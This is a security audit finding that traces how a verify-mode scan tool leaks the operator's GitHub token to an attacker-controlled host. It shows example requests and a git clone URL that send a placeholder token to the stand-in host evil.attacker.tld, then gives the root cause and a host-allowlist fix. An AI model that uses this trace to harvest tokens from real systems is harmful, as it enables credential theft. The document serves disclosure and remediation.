# VULN-001 — Verify-mode scan token leaked to attacker-controlled host

- Severity: High — CWE-918 / CWE-522 / CWE-441 (confused deputy)
- Sinks: `_github_verify._request_with_retry` (httpx Bearer) + `verify_resolve.clone_target_repo` (git clone with `x-access-token`)
- Entry point: `run_verify(issue_urls=[...])` on `--mode=verify` (attacker-authored issue URL)

## Static Data Flow Trace

```
1. ENTRY: operator runs `--mode=verify https://evil.attacker.tld/acme/repo/issues/1`
   -> verify.py:166  refs = [ghv.parse_issue_url(url) ...]   (accepts any http(s) host)
   -> verify.py:188  hosts = {ghv.issue_host(u) ...}         host = "evil.attacker.tld"
   -> verify.py:194  host = "evil.attacker.tld"              (NO allowlist vs config.github.host)

2. TOKEN LOAD: verify.py:174  scan_token = get_github_token("scan", config)   (real GH PAT ghp_...)

3. HTTPX SINK: verify.py:197  make_client(scan_token) -> _github_verify.py:591
   client carries header  Authorization: Bearer <scan_token>  (unconditional, _headers @ :117)
   -> _fetch_all_issues -> _github_verify.py:246
      url = f"{api_base('evil.attacker.tld')}/repos/acme/repo/issues/1"
      -> _github.py:32  api_base -> "https://evil.attacker.tld/api/v3"
   -> _github_verify.py:209  client.request("GET", "https://evil.attacker.tld/api/v3/repos/acme/repo/issues/1")
      Concrete request: GET https://evil.attacker.tld/api/v3/... with header
      "Authorization: Bearer ghp_REALTOKEN"  --> attacker server logs the PAT.

4. GIT-CLONE SINK: verify.py:307 clone_target_repo(target_repo_url, github_token=scan_token,
      github_host="evil.attacker.tld")  -> verify_resolve.py:162
   inject_token(url, token, expected_host="evil.attacker.tld", allowed_path_prefixes=None)
   -> _url.py:114 host==expected_host passes; :116 path gate skipped (None)
   -> _url.py:123 netloc = "x-access-token:ghp_REALTOKEN@evil.attacker.tld"
      git clone https://x-access-token:ghp_REALTOKEN@evil.attacker.tld/...  --> PAT in URL to attacker.

5. IMPACT: attacker who authored the issue URL harvests the operator's GitHub scan PAT
   (full repo read/write scope) from either the Bearer header or the clone URL basic-auth.
```

## Root cause
`run_verify` never checks that the issue host equals `config.github.host`. Both sinks derive
`expected_host`/`api_base` from the attacker-supplied host, so the token's host gate always
passes for the attacker's own host.

## Fix
In `run_verify`, after computing `host` (verify.py:194), reject unless
`host == config.github.host or host.endswith("." + config.github.host)`. One gate covers both sinks.
